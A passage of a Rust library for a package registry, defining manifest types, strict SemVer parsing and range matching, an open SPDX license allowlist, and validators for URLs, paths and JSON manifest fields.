//! Package Manifests (`xpscapes-pkg@1`), Two-Layer Namespacing, Strict SemVer,
//! Open SPDX License Verification, Generalized References, and Signed Package Records.
//!
//! 100% pure Rust `std` with zero external dependencies, matching `@xpscapes/protocol` bit-for-bit:
//! - `PKG_FORMAT = "xpscapes-pkg@1"`, `PKG_NAMESPACE = "xpscapes-pkg@1"`
//! - `MAX_PKG_MANIFEST_BYTES = 65536`, `MAX_PKG_REFERENCES = 32`, `MAX_PKG_SOURCES = 32`,
//!   `MAX_PKG_TAGS = 16`, `MAX_PKG_DEPENDENCIES = 64`
//! - `derive_package_id`: `"pkg1:" + hex(SHA-256("xpscapes:pkg1\0" || genesis_bytes))`
//! - Strict verify-before-parse SSHSIG (`present: true`, `verified: true`, `meets_human_custody`,
//!   and `Suite::is_hardware` when `require_hardware == true`).

use std::cmp::Ordering;
use std::collections::{BTreeMap, BTreeSet};
use std::fmt;

use crate::codec::{decode_base64, encode_base64, parse_json, JsonValue};
use crate::csexp1::{
    c_record, decode_canonical, encode_canonical, read_canonical_record, CanonicalValue,
};
use crate::keylog::LogState;
use crate::release_policy::{signer_at, SignerCheck};
use crate::sha256::{
    domain_sha256, is_prefixed_hex64, is_valid_keylog_id, is_valid_sha256_id, is_valid_stmt_id,
    is_valid_tree_id, statement_id,
};
use crate::sshsig::{
    key_line, read_public_key, verify_signature, PublicKey, SshSigPolicy, SshSigResult,
    XPSCAPES_APPLICATION,
};
use crate::suites::{meets_human_custody, suite_info, Suite};
use crate::tree::is_nfc;
use crate::venue::{is_venue_id, parse_iso_ms};

pub const PKG_FORMAT: &str = "xpscapes-pkg@1";
pub const PKG_NAMESPACE: &str = "xpscapes-pkg@1";
pub const MAX_PKG_MANIFEST_BYTES: usize = 65_536;
pub const MAX_PKG_RECORD_BYTES: usize = 65_536;
pub const MAX_PKG_REFERENCES: usize = 32;
pub const MAX_PKG_SOURCES: usize = 32;
pub const MAX_PKG_TAGS: usize = 16;
pub const MAX_PKG_DEPENDENCIES: usize = 64;
pub const MAX_PKG_CAPABILITIES: usize = 32;
pub const MAX_PKG_ENTRYPOINTS: usize = 16;
pub const MAX_PKG_HISTORY: i64 = 1024;
pub const MAX_PKG_CLOCK_SKEW_MS: i64 = 15 * 60 * 1000;
pub const MAX_PKG_SIGNATURE_CHARS: usize = 32_768;
pub const MAX_PKG_KEY_CHARS: usize = 16_384;
pub const MAX_PKG_STATEMENT_JSON_BYTES: usize = 120 * 1024;

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PkgError {
    TooLarge(String),
    BadRequest(String),
    Forbidden(String),
    Conflict(String),
}

impl PkgError {
    pub fn http_status(&self) -> u16 {
        match self {
            Self::TooLarge(_) => 413,
            Self::BadRequest(_) => 400,
            Self::Forbidden(_) => 403,
            Self::Conflict(_) => 409,
        }
    }

    pub fn message(&self) -> &str {
        match self {
            Self::TooLarge(m) | Self::BadRequest(m) | Self::Forbidden(m) | Self::Conflict(m) => m,
        }
    }
}

impl fmt::Display for PkgError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.message())
    }
}

impl std::error::Error for PkgError {}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum PackageKind {
    Scape,
    Plugin,
    Expression,
    Content,
    Skill,
    Prompt,
}

impl PackageKind {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Scape => "scape",
            Self::Plugin => "plugin",
            Self::Expression => "expression",
            Self::Content => "content",
            Self::Skill => "skill",
            Self::Prompt => "prompt",
        }
    }

    pub fn parse(s: &str) -> Option<Self> {
        match s {
            "scape" => Some(Self::Scape),
            "plugin" => Some(Self::Plugin),
            "expression" => Some(Self::Expression),
            "content" => Some(Self::Content),
            "skill" => Some(Self::Skill),
            "prompt" => Some(Self::Prompt),
            _ => None,
        }
    }
}

impl fmt::Display for PackageKind {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.as_str())
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum PackageRuntime {
    Pal,
    Ts,
    Rust,
    Wasm,
    Markdown,
    Data,
}

impl PackageRuntime {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Pal => "pal",
            Self::Ts => "ts",
            Self::Rust => "rust",
            Self::Wasm => "wasm",
            Self::Markdown => "markdown",
            Self::Data => "data",
        }
    }

    pub fn parse(s: &str) -> Option<Self> {
        match s {
            "pal" => Some(Self::Pal),
            "ts" => Some(Self::Ts),
            "rust" => Some(Self::Rust),
            "wasm" => Some(Self::Wasm),
            "markdown" => Some(Self::Markdown),
            "data" => Some(Self::Data),
            _ => None,
        }
    }
}

impl fmt::Display for PackageRuntime {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.as_str())
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum ReferenceKind {
    Docs,
    Manual,
    Spec,
    Video,
    Repo,
    Article,
    Package,
}

impl ReferenceKind {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Docs => "docs",
            Self::Manual => "manual",
            Self::Spec => "spec",
            Self::Video => "video",
            Self::Repo => "repo",
            Self::Article => "article",
            Self::Package => "package",
        }
    }

    pub fn parse(s: &str) -> Option<Self> {
        match s {
            "docs" => Some(Self::Docs),
            "manual" => Some(Self::Manual),
            "spec" => Some(Self::Spec),
            "video" => Some(Self::Video),
            "repo" => Some(Self::Repo),
            "article" => Some(Self::Article),
            "package" => Some(Self::Package),
            _ => None,
        }
    }
}

impl fmt::Display for ReferenceKind {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.as_str())
    }
}

/// Two-layer package reference: human-friendly channel alias, canonical author/slug, or immutable `pkg1:` digest.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum PackageRef {
    Alias { channel: String, slug: String },
    Canonical { author: String, slug: String },
    Digest { id: String },
}

impl PackageRef {
    pub fn to_wire_string(&self) -> String {
        match self {
            Self::Alias { channel, slug } => format!("@{channel}/{slug}"),
            Self::Canonical { author, slug } => format!("{author}/{slug}"),
            Self::Digest { id } => id.clone(),
        }
    }
}

impl fmt::Display for PackageRef {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(&self.to_wire_string())
    }
}

/// Strict SemVer 2.0.0 parsed version.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Semver {
    pub major: u64,
    pub minor: u64,
    pub patch: u64,
    pub prerelease: Vec<String>,
    pub build: Vec<String>,
}

impl fmt::Display for Semver {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{}.{}.{}", self.major, self.minor, self.patch)?;
        if !self.prerelease.is_empty() {
            write!(f, "-{}", self.prerelease.join("."))?;
        }
        if !self.build.is_empty() {
            write!(f, "+{}", self.build.join("."))?;
        }
        Ok(())
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SemverUpdate {
    Same,
    Downgrade,
    Patch,
    Minor,
    Major,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PackageSource {
    pub label: String,
    pub author: Option<String>,
    pub url: Option<String>,
    pub license: String,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PackageAttribution {
    pub author: String,
    pub person: Option<String>,
    pub sources: Vec<PackageSource>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PackageReference {
    pub kind: ReferenceKind,
    pub title: String,
    pub url: Option<String>,
    pub ref_id: Option<String>,
    pub publisher: Option<String>,
    pub notes: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PackageRequires {
    pub scape_core: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PackageManifest {
    pub format: String,
    pub name: String,
    pub kind: PackageKind,
    pub version: String,
    pub title: String,
    pub description: String,
    pub runtime: PackageRuntime,
    pub license: String,
    pub attribution: PackageAttribution,
    pub tags: Vec<String>,
    pub capabilities: Vec<String>,
    pub references: Vec<PackageReference>,
    pub dependencies: BTreeMap<String, String>,
    pub entrypoints: BTreeMap<String, String>,
    pub requires: Option<PackageRequires>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PackageRecordBody {
    pub v: i64,
    pub kind: String,
    pub package: Option<String>,
    pub sequence: i64,
    pub previous: Option<String>,
    pub author: String,
    pub name: String,
    pub package_kind: PackageKind,
    pub version: String,
    pub title: String,
    pub description: String,
    pub runtime: PackageRuntime,
    pub license: String,
    pub tree: String,
    pub manifest: String,
    pub attribution: PackageAttribution,
    pub tags: Option<Vec<String>>,
    pub issued: String,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PackageRecord {
    pub body: PackageRecordBody,
    pub package: String,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PackageSigner {
    pub key: String,
    pub keylog: String,
    pub signature: String,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SignedPackageStatement {
    pub record_bytes_base64: String,
    pub signer: PackageSigner,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PreviousPackage {
    pub id: String,
    pub package: String,
    pub name: String,
    pub sequence: i64,
    pub author: String,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct VerifiedPackageStatement {
    pub id: String,
    pub record: PackageRecord,
    pub statement: SignedPackageStatement,
}

#[derive(Debug, Clone)]
pub struct PreVerifiedPackage {
    pub record_bytes: Vec<u8>,
    pub normalized_key: String,
    pub pub_key: PublicKey,
}

/// Checks `^pkg1:[0-9a-f]{64}$`.
pub fn is_package_id(id: &str) -> bool {
    is_prefixed_hex64(id, "pkg1:")
}

/// Derives immutable genesis package ID: `"pkg1:" + hex(SHA-256("xpscapes:pkg1\0" || bytes))`.
pub fn derive_package_id(genesis_bytes: &[u8]) -> String {
    format!("pkg1:{}", domain_sha256("xpscapes:pkg1", genesis_bytes))
}

/// Enforces `^[a-z0-9](?:[a-z0-9-]{0,62}[a-z0-9])?$`.
pub fn is_valid_slug(s: &str) -> bool {
    let b = s.as_bytes();
    if b.is_empty() || b.len() > 64 {
        return false;
    }
    let is_alnum = |c: u8| c.is_ascii_lowercase() || c.is_ascii_digit();
    if !is_alnum(b[0]) || !is_alnum(b[b.len() - 1]) {
        return false;
    }
    b.iter().all(|&c| is_alnum(c) || c == b'-')
}

/// Rejects Unicode control characters (`Cc`) and bidirectional control characters (`Bidi_Control`).
pub(crate) fn is_safe_text(value: &str) -> bool {
    !value.chars().any(|c| {
        c.is_control()
            || matches!(
                c,
                '\u{061C}'
                    | '\u{200E}'
                    | '\u{200F}'
                    | '\u{202A}'..='\u{202E}'
                    | '\u{2066}'..='\u{2069}'
            )
    })
}

/// Rejects control characters except `\n` and `\t`, and rejects all bidirectional control characters.
pub(crate) fn is_safe_multiline_text(value: &str) -> bool {
    !value.chars().any(|c| {
        (c.is_control() && c != '\n' && c != '\t')
            || matches!(
                c,
                '\u{061C}'
                    | '\u{200E}'
                    | '\u{200F}'
                    | '\u{202A}'..='\u{202E}'
                    | '\u{2066}'..='\u{2069}'
            )
    })
}

/// Strict HTTPS-only URL validation with zero embedded credentials, whitespace, or control chars.
pub fn is_valid_https_url(url: &str) -> bool {
    if url.len() > 2048 || !is_safe_text(url) || !is_nfc(url) {
        return false;
    }
    let Some(rest) = url.strip_prefix("https://") else {
        return false;
    };
    if rest.is_empty() || rest.chars().any(|c| c.is_whitespace() || c == '\\') {
        return false;
    }
    let auth_end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let authority = &rest[..auth_end];
    if authority.is_empty() || authority.contains('@') {
        return false;
    }

    let (host, port_opt) = if let Some(after_bracket) = authority.strip_prefix('[') {
        let Some((ipv6, tail)) = after_bracket.split_once(']') else {
            return false;
        };
        if ipv6.is_empty() || !ipv6.bytes().all(|b| b.is_ascii_hexdigit() || b == b':') {
            return false;
        }
        let port = if tail.is_empty() {
            None
        } else if let Some(p) = tail.strip_prefix(':') {
            Some(p)
        } else {
            return false;
        };
        (ipv6, port)
    } else {
        match authority.split_once(':') {
            Some((h, p)) => (h, Some(p)),
            None => (authority, None),
        }
    };

    if let Some(p) = port_opt {
        if p.is_empty() || !p.bytes().all(|b| b.is_ascii_digit()) {
            return false;
        }
        match p.parse::<u16>() {
            Ok(port_num) if port_num >= 1 => {}
            _ => return false,
        }
    }

    if !authority.starts_with('[') {
        if host.is_empty()
            || host.starts_with('.')
            || host.ends_with('.')
            || host.starts_with('-')
            || host.ends_with('-')
            || host.contains("..")
            || !host.contains('.')
        {
            return false;
        }
        if !host
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-')
        {
            return false;
        }
    }
    true
}

/// Validates a relative entrypoint path (zero `..`, zero leading/trailing `/`, zero `\`, zero `:`).
pub fn is_safe_relative_path(path: &str) -> bool {
    if path.is_empty()
        || path.len() > 256
        || !is_safe_text(path)
        || !is_nfc(path)
        || path.starts_with('/')
        || path.ends_with('/')
        || path.contains('\\')
        || path.contains('\0')
        || path.contains(':')
    {
        return false;
    }
    for seg in path.split('/') {
        if seg.is_empty() || seg == "." || seg == ".." {
            return false;
        }
    }
    true
}

fn is_valid_capability(cap: &str) -> bool {
    let b = cap.as_bytes();
    if b.is_empty() || b.len() > 64 || !b[0].is_ascii_lowercase() {
        return false;
    }
    b.iter().all(|&c| {
        c.is_ascii_lowercase()
            || c.is_ascii_digit()
            || matches!(c, b'.' | b'_' | b':' | b'/' | b'-')
    })
}

fn is_valid_entrypoint_slot(slot: &str) -> bool {
    let b = slot.as_bytes();
    if b.is_empty() || b.len() > 32 || !b[0].is_ascii_lowercase() {
        return false;
    }
    b.iter()
        .all(|&c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == b'-' || c == b'_')
}

/// Parses two-layer package references:
/// - `@<channel>/<slug>` -> `PackageRef::Alias`
/// - `keylog1:<64-hex>/<slug>` -> `PackageRef::Canonical`
/// - `pkg1:<64-hex>` -> `PackageRef::Digest`
pub fn parse_package_ref(input: &str) -> Result<PackageRef, PkgError> {
    if input.is_empty() || input.len() > 160 || !is_safe_text(input) {
        return Err(PkgError::BadRequest(format!(
            "Invalid package reference: {input}"
        )));
    }
    if let Some(rest) = input.strip_prefix('@') {
        let Some((channel, slug)) = rest.split_once('/') else {
            return Err(PkgError::BadRequest(format!(
                "Alias package reference must be @<channel>/<slug>: {input}"
            )));
        };
        if slug.contains('/') || !is_valid_slug(channel) || !is_valid_slug(slug) {
            return Err(PkgError::BadRequest(format!(
                "Invalid channel or slug in alias reference: {input}"
            )));
        }
        return Ok(PackageRef::Alias {
            channel: channel.to_owned(),
            slug: slug.to_owned(),
        });
    }
    if input.starts_with("keylog1:") {
        let Some((author, slug)) = input.split_once('/') else {
            return Err(PkgError::BadRequest(format!(
                "Canonical package reference must be keylog1:<64-hex>/<slug>: {input}"
            )));
        };
        if slug.contains('/') || !is_valid_keylog_id(author) || !is_valid_slug(slug) {
            return Err(PkgError::BadRequest(format!(
                "Invalid canonical package reference: {input}"
            )));
        }
        return Ok(PackageRef::Canonical {
            author: author.to_owned(),
            slug: slug.to_owned(),
        });
    }
    if is_package_id(input) {
        return Ok(PackageRef::Digest {
            id: input.to_owned(),
        });
    }
    Err(PkgError::BadRequest(format!(
        "Package reference must be @<channel>/<slug>, keylog1:<64-hex>/<slug>, or pkg1:<64-hex>: {input}"
    )))
}

fn parse_non_neg_no_leading_zero(s: &str) -> Option<u64> {
    if s.is_empty() || !s.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    if s.len() > 1 && s.starts_with('0') {
        return None;
    }
    s.parse::<u64>().ok()
}

fn is_semver_ident_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'-'
}

/// Strict SemVer 2.0.0 parser.
pub fn parse_semver(input: &str) -> Result<Semver, PkgError> {
    let err = || PkgError::BadRequest(format!("Invalid SemVer version: {input}"));
    if input.is_empty() || input.len() > 128 || !input.is_ascii() {
        return Err(err());
    }
    let (without_build, build) = match input.split_once('+') {
        Some((head, b)) => {
            if b.is_empty() {
                return Err(err());
            }
            let mut parts = Vec::new();
            for seg in b.split('.') {
                if seg.is_empty() || !seg.bytes().all(is_semver_ident_char) {
                    return Err(err());
                }
                parts.push(seg.to_owned());
            }
            (head, parts)
        }
        None => (input, Vec::new()),
    };

    let (core, prerelease) = match without_build.split_once('-') {
        Some((head, pre)) => {
            if pre.is_empty() {
                return Err(err());
            }
            let mut parts = Vec::new();
            for seg in pre.split('.') {
                if seg.is_empty() || !seg.bytes().all(is_semver_ident_char) {
                    return Err(err());
                }
                if seg.bytes().all(|b| b.is_ascii_digit())
                    && seg.len() > 1
                    && seg.starts_with('0')
                {
                    return Err(err());
                }
                parts.push(seg.to_owned());
            }
            (head, parts)
        }
        None => (without_build, Vec::new()),
    };

    let mut nums = core.split('.');
    let major = nums.next().and_then(parse_non_neg_no_leading_zero).ok_or_else(err)?;
    let minor = nums.next().and_then(parse_non_neg_no_leading_zero).ok_or_else(err)?;
    let patch = nums.next().and_then(parse_non_neg_no_leading_zero).ok_or_else(err)?;
    if nums.next().is_some() {
        return Err(err());
    }

    Ok(Semver {
        major,
        minor,
        patch,
        prerelease,
        build,
    })
}

/// SemVer 2.0.0 precedence comparison (build metadata ignored per spec §10).
pub fn compare_semver(a: &Semver, b: &Semver) -> Ordering {
    match a
        .major
        .cmp(&b.major)
        .then_with(|| a.minor.cmp(&b.minor))
        .then_with(|| a.patch.cmp(&b.patch))
    {
        Ordering::Equal => {}
        ord => return ord,
    }
    match (a.prerelease.is_empty(), b.prerelease.is_empty()) {
        (true, true) => Ordering::Equal,
        (true, false) => Ordering::Greater,
        (false, true) => Ordering::Less,
        (false, false) => {
            for (ia, ib) in a.prerelease.iter().zip(b.prerelease.iter()) {
                let a_num = ia.bytes().all(|c| c.is_ascii_digit());
                let b_num = ib.bytes().all(|c| c.is_ascii_digit());
                let ord = match (a_num, b_num) {
                    (true, true) => ia.len().cmp(&ib.len()).then_with(|| ia.cmp(ib)),
                    (true, false) => Ordering::Less,
                    (false, true) => Ordering::Greater,
                    (false, false) => ia.cmp(ib),
                };
                if ord != Ordering::Equal {
                    return ord;
                }
            }
            a.prerelease.len().cmp(&b.prerelease.len())
        }
    }
}

/// Validates a SemVer range expression (`*`, `1.2.3`, `^1.2.3`, `~1.2.3`).
pub fn is_valid_semver_range(range: &str) -> bool {
    if range == "*" {
        return true;
    }
    let body = range
        .strip_prefix('^')
        .or_else(|| range.strip_prefix('~'))
        .unwrap_or(range);
    parse_semver(body).is_ok()
}

/// Evaluates whether `version` satisfies a strict SemVer range (`*`, `1.2.3`, `^1.2.3`, `~1.2.3`).
pub fn satisfies_semver_range(version: &Semver, range: &str) -> bool {
    if range == "*" {
        return version.prerelease.is_empty();
    }
    if let Some(rest) = range.strip_prefix('^') {
        let Ok(base) = parse_semver(rest) else {
            return false;
        };
        if !version.prerelease.is_empty()
            && (base.prerelease.is_empty()
                || (version.major, version.minor, version.patch)
                    != (base.major, base.minor, base.patch))
        {
            return false;
        }
        if compare_semver(version, &base) == Ordering::Less {
            return false;
        }
        let upper = if base.major > 0 {
            Semver {
                major: base.major.saturating_add(1),
                minor: 0,
                patch: 0,
                prerelease: Vec::new(),
                build: Vec::new(),
            }
        } else if base.minor > 0 {
            Semver {
                major: 0,
                minor: base.minor.saturating_add(1),
                patch: 0,
                prerelease: Vec::new(),
                build: Vec::new(),
            }
        } else {
            Semver {
                major: 0,
                minor: 0,
                patch: base.patch.saturating_add(1),
                prerelease: Vec::new(),
                build: Vec::new(),
            }
        };
        return compare_semver(version, &upper) == Ordering::Less;
    }
    if let Some(rest) = range.strip_prefix('~') {
        let Ok(base) = parse_semver(rest) else {
            return false;
        };
        if !version.prerelease.is_empty()
            && (base.prerelease.is_empty()
                || (version.major, version.minor, version.patch)
                    != (base.major, base.minor, base.patch))
        {
            return false;
        }
        if compare_semver(version, &base) == Ordering::Less {
            return false;
        }
        let upper = Semver {
            major: base.major,
            minor: base.minor.saturating_add(1),
            patch: 0,
            prerelease: Vec::new(),
            build: Vec::new(),
        };
        return compare_semver(version, &upper) == Ordering::Less;
    }
    match parse_semver(range) {
        Ok(exact) => compare_semver(version, &exact) == Ordering::Equal,
        Err(_) => false,
    }
}

/// Classifies a version transition (`Same | Downgrade | Patch | Minor | Major`).
pub fn classify_semver_update(from: &Semver, to: &Semver) -> SemverUpdate {
    match compare_semver(from, to) {
        Ordering::Equal => SemverUpdate::Same,
        Ordering::Greater => SemverUpdate::Downgrade,
        Ordering::Less => {
            if to.major > from.major {
                SemverUpdate::Major
            } else if to.minor > from.minor {
                SemverUpdate::Minor
            } else {
                SemverUpdate::Patch
            }
        }
    }
}

const OPEN_SPDX_LICENSES: &[&str] = &[
    // OSI-approved open-source software licenses
    "0BSD",
    "AGPL-3.0-only",
    "AGPL-3.0-or-later",
    "Apache-2.0",
    "Artistic-2.0",
    "BlueOak-1.0.0",
    "BSD-2-Clause",
    "BSD-3-Clause",
    "BSD-3-Clause-Clear",
    "BSL-1.0",
    "EPL-2.0",
    "EUPL-1.2",
    "GPL-2.0-only",
    "GPL-2.0-or-later",
    "GPL-3.0-only",
    "GPL-3.0-or-later",
    "ISC",
    "LGPL-2.1-only",
    "LGPL-2.1-or-later",
    "LGPL-3.0-only",
    "LGPL-3.0-or-later",
    "MIT",
    "MIT-0",
    "MPL-2.0",
    "OFL-1.1",
    "Unlicense",
    "UPL-1.0",
    "WTFPL",
    "Zlib",
    // Open free-culture content, art, data & hardware licenses (zero NC/ND restrictions)
    "CC0-1.0",
    "CC-BY-3.0",
    "CC-BY-4.0",
    "CC-BY-SA-3.0",
    "CC-BY-SA-4.0",
    "CERN-OHL-P-2.0",
    "CERN-OHL-S-2.0",
    "CERN-OHL-W-2.0",
    "GFDL-1.3-only",
    "GFDL-1.3-or-later",
    "ODbL-1.0",
    "ODC-By-1.0",
    "PDDL-1.0",
];

fn is_single_open_spdx(token: &str) -> bool {
    OPEN_SPDX_LICENSES.contains(&token)
}

/// Verifies an open SPDX license identifier or simple `OR` / `AND` compound expression.
/// Rejects proprietary, `UNLICENSED`, `LicenseRef-*`, `CC-BY-NC-*`, and malformed strings.
pub fn is_open_spdx_license(license: &str) -> bool {
    if license.is_empty() || license.len() > 128 || !license.is_ascii() || !is_safe_text(license) {
        return false;
    }
    let trimmed = license.trim();
    if trimmed != license {
        return false;
    }
    let expr = trimmed
        .strip_prefix('(')
        .and_then(|s| s.strip_suffix(')'))
        .unwrap_or(trimmed);
    if expr.is_empty() {
        return false;
    }
    let mut saw_atom = false;
    let mut expect_atom = true;
    for part in expr.split(' ') {
        if part.is_empty() {
            return false;
        }
        if expect_atom {
            let atom = part
                .strip_prefix('(')
                .and_then(|s| s.strip_suffix(')'))
                .unwrap_or(part);
            if !is_single_open_spdx(atom) {
                return false;
            }
            saw_atom = true;
            expect_atom = false;
        } else {
            if part != "OR" && part != "AND" {
                return false;
            }
            expect_atom = true;
        }
    }
    saw_atom && !expect_atom
}

fn json_object_checked<'a>(
    val: &'a JsonValue,
    allowed: &[&str],
    context: &str,
) -> Result<BTreeMap<&'a str, &'a JsonValue>, PkgError> {
    let Some(entries) = val.as_object() else {
        return Err(PkgError::BadRequest(format!("{context} must be a JSON object.")));
    };
    let mut map = BTreeMap::new();
    for (k, v) in entries {
        if !is_nfc(k) || !is_safe_text(k) {
            return Err(PkgError::BadRequest(format!(
                "Invalid key in {context}."
            )));
        }
        if !allowed.contains(&k.as_str()) {
            return Err(PkgError::BadRequest(format!(
                "Unexpected field in {context}: {k}"
            )));
        }
        if map.insert(k.as_str(), v).is_some() {
            return Err(PkgError::BadRequest(format!(
                "Duplicate field in {context}: {k}"
            )));
        }
    }
    Ok(map)
}

fn json_req_str<'a>(
    map: &BTreeMap<&'a str, &'a JsonValue>,
    key: &str,
    context: &str,
) -> Result<&'a str, PkgError> {
    let Some(v) = map.get(key) else {
        return Err(PkgError::BadRequest(format!(
            "Missing required field {context}.{key}."
        )));
    };
    let Some(s) = v.as_str() else {
        return Err(PkgError::BadRequest(format!(
            "{context}.{key} must be a string."
        )));
    };
    if !is_nfc(s) || !is_safe_text(s) {
        return Err(PkgError::BadRequest(format!(
            "{context}.{key} must be safe NFC text without control or bidi characters."
        )));
    }
    Ok(s)
}

fn json_opt_str<'a>(
    map: &BTreeMap<&'a str, &'a JsonValue>,
    key: &str,
    context: &str,
) -> Result<Option<&'a str>, PkgError> {
    let Some(v) = map.get(key) else {
        return Ok(None);
    };
    let Some(s) = v.as_str() else {
        return Err(PkgError::BadRequest(format!(
            "{context}.{key} must be a string."
        )));
    };
    if !is_nfc(s) || !is_safe_text(s) {
        return Err(PkgError::BadRequest(format!(
            "{context}.{key} must be safe NFC text without control or bidi characters."
        )));
    }
    Ok(Some(s))
}

fn parse_attribution_json(val: &JsonValue) -> Result<PackageAttribution, PkgError> {
    const ALLOWED: [&str; 3] = ["author", "person", "sources"];
    let map = json_object_checked(val, &ALLOWED, "attribution")?;
    let author = json_req_str(&map, "author", "attribution")?;
    if author.trim().is_empty() || author.encode_utf16().count() > 120 {
        return Err(PkgError::BadRequest(
            "attribution.author must be 1..120 characters.".into(),
        ));
    }
    let person = match json_opt_str(&map, "person", "attribution")? {
        Some(p) => {
            if !is_valid_keylog_id(p) {
                return Err(PkgError::BadRequest(
                    "attribution.person must be keylog1:<64 hex>.".into(),
                ));
            }
            Some(p.to_owned())
        }
        None => None,
    };

    let mut sources = Vec::new();
    if let Some(raw_sources) = map.get("sources") {
        let Some(arr) = raw_sources.as_array() else {
            return Err(PkgError::BadRequest(
                "attribution.sources must be an array.".into(),
            ));
        };
        if arr.len() > MAX_PKG_SOURCES {
            return Err(PkgError::BadRequest(format!(
                "attribution.sources exceeds maximum of {MAX_PKG_SOURCES}."
            )));
        }
        const SRC_ALLOWED: [&str; 4] = ["label", "author", "url", "license"];
        for item in arr {
            let sm = json_object_checked(item, &SRC_ALLOWED, "attribution.sources[]")?;
            let label = json_req_str(&sm, "label", "attribution.sources[]")?;
            if label.trim().is_empty() || label.encode_utf16().count() > 160 {
                return Err(PkgError::BadRequest(
                    "attribution.sources[].label must be 1..160 characters.".into(),
                ));
            }
            let src_author = match json_opt_str(&sm, "author", "attribution.sources[]")? {
                Some(a) => {
                    if a.trim().is_empty() || a.encode_utf16().count() > 120 {
                        return Err(PkgError::BadRequest(
                            "attribution.sources[].author must be 1..120 characters.".into(),
                        ));
                    }
                    Some(a.trim().to_owned())
                }
                None => None,
            };
            let url = match json_opt_str(&sm, "url", "attribution.sources[]")? {
                Some(u) => {
                    if !is_valid_https_url(u) {
                        return Err(PkgError::BadRequest(
                            "attribution.sources[].url must be an https:// URL without credentials."
                                .into(),
                        ));
                    }
                    Some(u.to_owned())
                }
                None => None,
            };
            let license = json_req_str(&sm, "license", "attribution.sources[]")?;
            if !is_open_spdx_license(license) {
                return Err(PkgError::BadRequest(format!(
                    "attribution.sources[].license must be an open SPDX license: {license}"
                )));
            }
            sources.push(PackageSource {
                label: label.trim().to_owned(),
                author: src_author,
                url,
                license: license.to_owned(),
            });
        }
    }

    Ok(PackageAttribution {
        author: author.trim().to_owned(),
        person,
        sources,
    })
}

fn is_valid_package_ref_target(r: &str) -> bool {
    is_package_id(r) || is_venue_id(r) || is_valid_stmt_id(r) || parse_package_ref(r).is_ok()
}

fn parse_references_json(val: &JsonValue) -> Result<Vec<PackageReference>, PkgError> {
    let Some(arr) = val.as_array() else {
        return Err(PkgError::BadRequest("references must be an array.".into()));
    };
    if arr.len() > MAX_PKG_REFERENCES {
        return Err(PkgError::BadRequest(format!(
            "references exceeds maximum of {MAX_PKG_REFERENCES}."
        )));
    }
    const ALLOWED: [&str; 6] = ["kind", "title", "url", "ref", "publisher", "notes"];
    let mut out = Vec::with_capacity(arr.len());
    for item in arr {
        let rm = json_object_checked(item, &ALLOWED, "references[]")?;
        let kind_str = json_req_str(&rm, "kind", "references[]")?;
        let kind = ReferenceKind::parse(kind_str).ok_or_else(|| {
            PkgError::BadRequest(format!("Invalid reference kind: {kind_str}"))
        })?;
        let title = json_req_str(&rm, "title", "references[]")?;
        if title.trim().is_empty() || title.encode_utf16().count() > 160 {
            return Err(PkgError::BadRequest(
                "references[].title must be 1..160 characters.".into(),
            ));
        }
        let url_opt = json_opt_str(&rm, "url", "references[]")?;
        let ref_opt = json_opt_str(&rm, "ref", "references[]")?;

        let (url, ref_id) = match kind {
            ReferenceKind::Package => {
                if url_opt.is_some() {
                    return Err(PkgError::BadRequest(
                        "Package reference must use `ref`, not `url`.".into(),
                    ));
                }
                let r = ref_opt.ok_or_else(|| {
                    PkgError::BadRequest("Package reference requires `ref`.".into())
                })?;
                if !is_valid_package_ref_target(r) {
                    return Err(PkgError::BadRequest(format!(
                        "Invalid package reference target: {r}"
                    )));
                }
                (None, Some(r.to_owned()))
            }
            _ => {
                if ref_opt.is_some() {
                    return Err(PkgError::BadRequest(
                        "Non-package reference must use `url`, not `ref`.".into(),
                    ));
                }
                let u = url_opt.ok_or_else(|| {
                    PkgError::BadRequest("Reference requires an https:// `url`.".into())
                })?;
                if !is_valid_https_url(u) {
                    return Err(PkgError::BadRequest(format!(
                        "Reference URL must be https:// without credentials or control chars: {u}"
                    )));
                }
                (Some(u.to_owned()), None)
            }
        };

        let publisher = match json_opt_str(&rm, "publisher", "references[]")? {
            Some(p) => {
                if p.trim().is_empty() || p.encode_utf16().count() > 120 {
                    return Err(PkgError::BadRequest(
                        "references[].publisher must be 1..120 characters.".into(),
                    ));
                }
                Some(p.trim().to_owned())
            }
